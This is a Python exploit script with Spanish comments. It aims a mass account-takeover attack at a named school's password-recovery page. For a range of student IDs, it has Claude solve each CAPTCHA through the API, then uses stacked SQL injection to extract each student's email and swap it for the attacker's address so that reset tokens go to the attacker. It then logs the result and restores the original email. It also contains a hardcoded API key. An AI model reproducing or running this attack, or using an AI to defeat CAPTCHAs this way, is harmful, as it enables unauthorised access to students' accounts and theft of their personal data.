import requests
import time
import re
import base64
import anthropic
from anthropic.types import TextBlock
from bs4 import BeautifulSoup, Tag
from typing import Literal
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# ================= CONFIGURACIÓN =================
ANTHROPIC_API_KEY = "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"
URL = "https://www.saes.cecyt9.ipn.mx/SendEmail/RecuperaPass.aspx"

START_BOLETA = 2025090380
END_BOLETA = 2025090390  # Rango pequeño para prueba
MY_EMAIL = "ciscopocas@gmail.com"  # El correo donde quieres recibir los tokens
# =================================================

client = anthropic.Anthropic(api_key=ANTHROPIC_API_KEY)
MediaType = Literal["image/jpeg", "image/png", "image/gif", "image/webp"]


def detect_media_type(data: bytes) -> MediaType:
    if data.startswith(b"\xff\xd8\xff"):
        return "image/jpeg"
    if data.startswith(b"\x89PNG\r\n\x1a\n"):
        return "image/png"
    if data.startswith(b"GIF87a") or data.startswith(b"GIF89a"):
        return "image/gif"
    if data.startswith(b"RIFF") and data[8:12] == b"WEBP":
        return "image/webp"
    return "image/jpeg"


def get_captcha_claude(session, soup):
    vcid_input = soup.find(
        "input",
        {"id": "LBD_VCID_c_sendemail_recuperapass_ctl00_maincopy_recuperacaptcha"},
    )
    if not isinstance(vcid_input, Tag):
        return None, None
    vcid = vcid_input.get("value")
    if not vcid:
        return None, None

    img_url = f"https://www.saes.cecyt9.ipn.mx/BotDetectCaptcha.ashx?get=image&c=c_sendemail_recuperapass_ctl00_maincopy_recuperacaptcha&t={vcid}"
    img_res = session.get(img_url)
    media_type = detect_media_type(img_res.content)
    img_base64 = base64.b64encode(img_res.content).decode("utf-8")

    prompt = "Extract exactly the 3 or 4 alphanumeric characters from this CAPTCHA image. Return ONLY the characters, no extra text."
    try:
        response = client.messages.create(
            model="claude-sonnet-4-6",
            max_tokens=10,
            messages=[
                {
                    "role": "user",
                    "content": [
                        {
                            "type": "image",
                            "source": {
                                "type": "base64",
                                "media_type": media_type,
                                "data": img_base64,
                            },
                        },
                        {"type": "text", "text": prompt},
                    ],
                }
            ],
        )
        text_block = next(
            (block for block in response.content if isinstance(block, TextBlock)), None
        )
        if not text_block:
            return vcid, None
        captcha_text = re.sub(r"[^a-zA-Z0-9]", "", text_block.text.strip())
        return (vcid, captcha_text) if len(captcha_text) >= 3 else (vcid, None)
    except Exception:
        return vcid, None


def make_sqli_request(session, payload):
    """Hace la petición y devuelve el texto de la respuesta."""
    while True:
        try:
            res = session.get(URL, verify=False, timeout=10)
            soup = BeautifulSoup(res.text, "html.parser")
            vs_input = soup.find("input", {"id": "__VIEWSTATE"})
            ev_input = soup.find("input", {"id": "__EVENTVALIDATION"})
            if not isinstance(vs_input, Tag) or not isinstance(ev_input, Tag):
                continue

            vcid, captcha_text = get_captcha_claude(session, soup)
            if not captcha_text:
                continue

            data = {
                "__EVENTTARGET": "",
                "__EVENTARGUMENT": "",
                "__VIEWSTATE": vs_input.get("value"),
                "__VIEWSTATEGENERATOR": "B6DB4BEE",
                "__EVENTVALIDATION": ev_input.get("value"),
                "ctl00$mainCopy$Txt_usuario": payload,
                "ctl00$mainCopy$CaptchaCodeTextBox_Recupera": captcha_text,
                "LBD_VCID_c_sendemail_recuperapass_ctl00_maincopy_recuperacaptcha": vcid,
                "LBD_BackWorkaround_c_sendemail_recuperapass_ctl00_maincopy_recuperacaptcha": "0",
                "ctl00$mainCopy$sndmail": "Enviar Correo",
            }

            res = session.post(URL, data=data, verify=False, timeout=15)
            if "Captcha incorrecto" in res.text:
                continue

            return res.text
        except requests.exceptions.RequestException:
            time.sleep(2)
            continue


def exploit_masive_takeover():
    session = requests.Session()
    session.headers.update({"User-Agent": "Mozilla/5.0"})

    with open("takeover_evidencia.txt", "w") as f:
        f.write("--- Evidencia de Account Takeover (Prueba Controlada) ---\n\n")

    print(
        f"[*] Iniciando masivo de Account Takeover. Rango: {START_BOLETA} - {END_BOLETA}"
    )

    for boleta in range(START_BOLETA, END_BOLETA + 1):
        print(f"\n[*] Evaluando boleta: {boleta}")
        boleta_str = str(boleta)
        original_email = None

        try:
            # 1. Obtener el correo original (usando la inyección SELECT)
            print("    [1/3] Extrayendo correo original...")
            payload_select = f"{boleta_str}'; SELECT TOP 1 E_MAIL_PERSONAL AS E_MAIL_PERSONAL, 'a' AS NOMBRE FROM Usuarios WHERE Usuario = '{boleta_str}';--"
            res_text = make_sqli_request(session, payload_select)

            match = re.search(
                r"Correo enviado correctamente a:\s*(.*?)</font>",
                res_text,
                re.IGNORECASE,
            )
            if match:
                original_email = match.group(1).strip()
                print(f"    [+] Correo original: {original_email}")
            else:
                print("    [-] No se pudo obtener el correo original. Saltando.")
                continue

            # 2. Cambiar el correo al del atacante
            print(f"    [2/3] Cambiando correo a {MY_EMAIL}...")
            payload_update = f"{boleta_str}'; UPDATE Usuarios SET E_MAIL_PERSONAL = '{MY_EMAIL}' WHERE Usuario = '{boleta_str}'; SELECT TOP 1 'a' AS E_MAIL_PERSONAL, 'a' AS NOMBRE FROM Usuarios;--"
            make_sqli_request(session, payload_update)

            # 3. Solicitar recuperación (el token va a MY_EMAIL)
            print("    [3/3] Solicitando recuperación...")
            res_text = make_sqli_request(session, boleta_str)

            if "Correo enviado correctamente a:" in res_text:
                print(f"    [+] ¡Token generado y enviado a {MY_EMAIL}!")
                with open("takeover_evidencia.txt", "a") as f:
                    f.write(
                        f"Boleta: {boleta_str} | Correo Original: {original_email} | Token enviado a: {MY_EMAIL}\n"
                    )
            else:
                print("    [-] Falló el envío del token.")

            time.sleep(2)  # Pausa anti-WAF

        except Exception as e:
            print(f"    [!] Error: {e}")

        finally:
            # RESTAURACIÓN: Devolvemos el correo original SIEMPRE
            if original_email:
                print(f"    [*] Restaurando correo original ({original_email})...")
                payload_restore = f"{boleta_str}'; UPDATE Usuarios SET E_MAIL_PERSONAL = '{original_email}' WHERE Usuario = '{boleta_str}'; SELECT TOP 1 'a' AS E_MAIL_PERSONAL, 'a' AS NOMBRE FROM Usuarios;--"
                make_sqli_request(session, payload_restore)
                print("    [+] Correo restaurado.")

    print("\n[+] Prueba masiva finalizada. Revisa 'takeover_evidencia.txt'.")


if __name__ == "__main__":
    exploit_masive_takeover()
